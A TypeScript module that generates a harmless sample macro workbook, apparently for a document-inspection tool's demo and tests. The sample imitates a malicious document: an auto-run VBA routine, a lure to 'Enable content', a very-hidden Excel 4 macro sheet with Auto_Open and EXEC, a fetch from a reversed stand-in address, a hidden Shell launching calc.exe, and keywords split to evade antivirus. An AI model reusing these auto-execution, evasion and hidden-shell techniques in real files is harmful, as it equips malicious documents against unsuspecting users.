/**
 * An invented workbook for “Try a sample”, made in memory when somebody asks for it. There's no such file in Tiffin. Its
 * macros would show a text from an address that doesn't exist, and the calculator. Tests make their own files with this, too.
 */
import { zipSync, type Zippable } from 'fflate';
import { loadXlsx } from '../../lib/sheets';

const encode = (text: string) => new TextEncoder().encode(text);
const ascii = (text: string) => Uint8Array.from(text, (c) => c.charCodeAt(0));
const join = (...parts: (Uint8Array | number[])[]): Uint8Array => {
	const out = new Uint8Array(parts.reduce((n, part) => n + part.length, 0));
	let at = 0;
	for (const part of parts) {
		out.set(part, at);
		at += part.length;
	}
	return out;
};
const u16 = (value: number) => [value & 255, (value >> 8) & 255];
const u32 = (value: number) => [...u16(value & 0xffff), ...u16(value >>> 16)];
const wide = (text: string) => join(...Array.from({ length: text.length }, (_, i) => u16(text.charCodeAt(i))));

/** VBA's own packing, without really packing: everything may stand as it is. */
export function pack(bytes: Uint8Array): Uint8Array {
	const pieces: (Uint8Array | number[])[] = [[1]];
	for (let at = 0; at < bytes.length; at += 4096) {
		const piece = bytes.subarray(at, at + 4096);
		if (piece.length > 3600) {
			pieces.push(u16(0x3fff), piece, new Uint8Array(4096 - piece.length));
			continue;
		}
		const groups = Array.from({ length: Math.ceil(piece.length / 8) }, (_, i) => join([0], piece.subarray(i * 8, i * 8 + 8)));
		pieces.push(u16(0xb000 | (groups.reduce((n, group) => n + group.length, 0) - 1)), ...groups);
	}
	return join(...pieces);
}

export interface Written {
	name: string;
	code: string;
	/** Belongs to the workbook or a sheet. */
	class?: boolean;
	/** What stands before the code: VBA's compiled copy. */
	compiled?: Uint8Array;
}

/** The streams of a VBA project (MS-OVBA), by their path. */
export function projectStreams(modules: readonly Written[]): Record<string, Uint8Array> {
	const record = (id: number, data: Uint8Array | number[] = []) => join(u16(id), u32(data.length), data);
	const both = (id: number, other: number, text: string) => join(record(id, ascii(text)), record(other, wide(text)));
	const none = new Uint8Array();
	const dir = join(
		record(1, u32(3)), record(2, u32(1033)), record(0x14, u32(1033)), record(3, u16(1252)), record(4, ascii('VBAProject')), both(5, 0x40, ''), both(6, 0x3d, ''), record(7, u32(0)), record(8, u32(0)),
		u16(9), u32(4), u32(1), u16(1), both(0xc, 0x3c, ''), record(0xf, u16(modules.length)), record(0x13, u16(0xffff)),
		...modules.map(({ name, class: own, compiled = none }) => join(
			record(0x19, ascii(name)), record(0x47, wide(name)), both(0x1a, 0x32, name), both(0x1c, 0x48, ''), record(0x31, u32(compiled.length)), record(0x1e, u32(0)), record(0x2c, u16(0xffff)), record(own ? 0x22 : 0x21), record(0x2b)
		)),
		record(0x10)
	);
	const out: Record<string, Uint8Array> = {
		PROJECT: ascii(modules.map(({ name, class: own }) => (own ? `Document=${name}/&H00000000` : `Module=${name}`)).join('\r\n')),
		'VBA/dir': pack(dir),
		'VBA/_VBA_PROJECT': Uint8Array.from([0xcc, 0x61, 0xff, 0xff, 0, 0, 0])
	};
	for (const { name, code, compiled = none } of modules) out[`VBA/${name}`] = join(compiled, pack(encode(`Attribute VB_Name = "${name}"\r\n${code.replaceAll('\n', '\r\n')}\r\n`)));
	return out;
}

/** A compound file, as old Office files and VBA projects are. */
export async function compound(streams: Record<string, Uint8Array>): Promise<Uint8Array> {
	const { CFB } = await loadXlsx();
	const file = CFB.utils.cfb_new();
	for (const [path, data] of Object.entries(streams)) CFB.utils.cfb_add(file, `/${path}`, data);
	return new Uint8Array(CFB.write(file, { type: 'array' }) as ArrayBuffer);
}

const XML = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>';
const OFFICE = 'http://schemas.openxmlformats.org';
const MICROSOFT = 'http://schemas.microsoft.com/office/2006/relationships';
const link = (id: string, type: string, target: string) => `<Relationship Id="${id}" Type="${type}" Target="${target}"/>`;
const links = (...list: string[]) => `${XML}<Relationships xmlns="${OFFICE}/package/2006/relationships">${list.join('')}</Relationships>`;
const plainText = (text: string) => text.replaceAll('&', '&amp;').replaceAll('<', '&lt;').replaceAll('"', '&quot;');

export interface Book {
	rows: string[][];
	/** Formulas of Excel 4, on a hidden sheet. */
	macros?: string[];
	/** The name that Excel runs by itself. */
	auto?: string;
	project?: Uint8Array;
}

/** A workbook with one sheet, a hidden one with old macros, and a VBA project. Without its macros, Excel can open it. */
export function writeWorkbook({ rows, macros = [], auto, project }: Book): Blob {
	const main = `${OFFICE}/spreadsheetml/2006/main`;
	const own = `${OFFICE}/officeDocument/2006/relationships`;
	const cells = (list: string[][], write: (text: string, address: string) => string) =>
		list.map((row, r) => `<row r="${r + 1}">${row.map((text, c) => (text ? write(text, `${'ABCDEFGH'[c]!}${r + 1}`) : '')).join('')}</row>`).join('');
	const type = (name: string, kind: string) => `<Override PartName="/xl/${name}" ContentType="application/vnd.${kind}"/>`;
	const parts: Record<string, string | Uint8Array> = {
		'[Content_Types].xml': [
			`${XML}<Types xmlns="${OFFICE}/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/>`,
			project ? '<Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/>' : '',
			type('workbook.xml', 'ms-excel.sheet.macroEnabled.main+xml'), type('worksheets/sheet1.xml', 'openxmlformats-officedocument.spreadsheetml.worksheet+xml'),
			macros.length ? type('macrosheets/sheet1.xml', 'ms-excel.macrosheet+xml') : '', '</Types>'
		].join(''),
		'_rels/.rels': links(link('rId1', `${own}/officeDocument`, 'xl/workbook.xml')),
		'xl/workbook.xml': [
			`${XML}<workbook xmlns="${main}" xmlns:r="${own}"><sheets><sheet name="Prices" sheetId="1" r:id="rId1"/>`, macros.length ? '<sheet name="Data" sheetId="2" state="veryHidden" r:id="rId2"/>' : '', '</sheets>',
			auto ? `<definedNames><definedName name="${auto}" hidden="1">Data!$A$1</definedName></definedNames>` : '', '</workbook>'
		].join(''),
		'xl/_rels/workbook.xml.rels': links(link('rId1', `${own}/worksheet`, 'worksheets/sheet1.xml'), macros.length ? link('rId2', `${MICROSOFT}/xlMacrosheet`, 'macrosheets/sheet1.xml') : '', project ? link('rId3', `${MICROSOFT}/vbaProject`, 'vbaProject.bin') : ''),
		'xl/worksheets/sheet1.xml': `${XML}<worksheet xmlns="${main}"><cols><col min="1" max="1" width="44" customWidth="1"/></cols><sheetData>${cells(rows, (text, address) => (/^\d+$/.test(text) ? `<c r="${address}"><v>${text}</v></c>` : `<c r="${address}" t="inlineStr"><is><t>${plainText(text)}</t></is></c>`))}</sheetData></worksheet>`
	};
	if (macros.length) parts['xl/macrosheets/sheet1.xml'] = `${XML}<xm:macrosheet xmlns="${main}" xmlns:xm="http://schemas.microsoft.com/office/excel/2006/main"><sheetData>${cells(macros.map((text) => [text]), (text, address) => `<c r="${address}"><f>${plainText(text)}</f><v>0</v></c>`)}</sheetData></xm:macrosheet>`;
	if (project) parts['xl/vbaProject.bin'] = project;
	const zip: Zippable = {};
	for (const [name, data] of Object.entries(parts)) zip[name] = typeof data === 'string' ? encode(data) : data;
	return new Blob([zipSync(zip, { level: 6, mtime: new Date(1980, 0, 1, 12) }) as Uint8Array<ArrayBuffer>], { type: 'application/vnd.ms-excel.sheet.macroEnabled.12' });
}

/** Written with ~ in the middle of words, because antivirus programs look for some of them in web pages. */
const whole = (text: string) => text.replaceAll('~', '');
const OPENING = `Private Sub Work~book_Op~en()
    ' Excel runs this as soon as somebody clicks "Enable content"
    ShowPrices
End Sub`;
const PRICES = `' Invented for this example. The address doesn't exist, and the program is the calculator.
Sub ShowPrices()
    Dim address As String, program As String
    address = "ht" & "tps://" & StrRev~erse("elpmaxe.secirp") & "/list"
    program = Ch~r(99) & Ch~r(97) & Ch~r(108) & Ch~r(99) & ".exe"

    With Create~Object("MSX~ML2.XM" & "LHT~TP")
        .Open "GET", address, False
        .send
        Sheets("Prices").Range("A3").Value = .response~Text
    End With
    She~ll program, vbHi~de
End Sub

Function WithTax(price As Double) As Double
    WithTax = price * 1.18
End Function`;

export async function sampleFile(): Promise<Blob> {
	const project = await compound(projectStreams([{ name: 'ThisWorkbook', class: true, code: whole(OPENING) }, { name: 'Prices', code: whole(PRICES) }]));
	return writeWorkbook({
		rows: [['Price list 2027'], [], ['Click “Enable content” to see the prices.'], [], ['Notebook', '60'], ['Pen', '10'], ['Lunch box', '450']],
		macros: [whole('CH~AR(99)&CH~AR(97)&"lc"&".exe"'), whole('EX~EC(A1)'), 'HALT()'],
		auto: whole('_xlnm.Auto~_Op~en'),
		project
	});
}
